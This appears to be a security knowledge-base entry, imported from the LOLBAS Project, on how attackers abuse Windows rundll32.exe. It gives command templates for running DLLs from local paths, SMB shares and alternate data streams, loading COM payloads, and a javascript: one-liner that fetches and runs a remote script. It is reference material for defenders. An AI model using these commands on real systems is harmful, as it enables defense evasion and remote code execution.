---
title: "Rundll32.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, execute]
---
# Rundll32.exe

Used by Windows to execute dll files

## How attackers use it
- **Execute** (T1218.011): First part should be a DLL file (any extension accepted), EntryPoint should be the name of the entry point in the DLL file to execute.
  `rundll32.exe {PATH},EntryPoint`
- **Execute** (T1218.011): Execute a DLL from an SMB share. EntryPoint is the name of the entry point in the DLL file to execute.
  `rundll32.exe {PATH_SMB:.dll},EntryPoint`
- **Execute** (T1218.011): Use Rundll32.exe to execute a JavaScript script that calls a remote JavaScript script.
  `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:{REMOTEURL}")`
- **ADS** (T1564.004): Use Rundll32.exe to execute a .DLL file stored in an Alternate Data Stream (ADS).
  `rundll32 "{PATH}:ADSDLL.dll",DllMain`
- **Execute** (T1218.011): Use Rundll32.exe to load a registered or hijacked COM Server payload. Also works with ProgID.
  `rundll32.exe -sta {CLSID}`

## Normal locations
- `C:\Windows\System32\rundll32.exe`
- `C:\Windows\SysWOW64\rundll32.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
